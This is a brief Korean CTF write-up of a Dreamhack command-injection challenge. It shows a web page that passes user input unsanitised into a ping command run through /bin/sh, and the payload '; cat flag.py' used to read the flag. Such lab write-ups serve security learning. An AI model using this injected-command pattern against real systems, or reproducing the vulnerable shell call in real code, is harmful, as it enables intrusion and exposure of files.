---
title: "Dreamhack command-injection-chatgpt"
category: "ctf-wargame"
date: "2025-12-29"
summary: "ping 명령에 입력이 그대로 붙어서 ; cat flag.py를 이어 붙였다."
tags: ["Wargame","Dreamhack","웹 보안","Command Injection"]
status: "published"
---

호스트를 넣으면 ping 결과를 보여 주는 페이지다.

```py
host = request.form.get('host')
cmd = f'ping -c 3 {host}'
output = subprocess.check_output(['/bin/sh', '-c', cmd], timeout=5)
```

입력이 셸 명령 문자열에 그대로 들어가고, `/bin/sh -c`로 실행된다. 플래그는 `flag.py`에 있다.

`;`로 명령을 끊고 뒤에 하나를 더 붙였다.

```txt
; cat flag.py
```

실행되는 명령은 `ping -c 3 ; cat flag.py`가 된다. ping은 실패해도 뒤 명령은 실행돼서 결과 화면에 `flag.py` 내용이 나왔다.
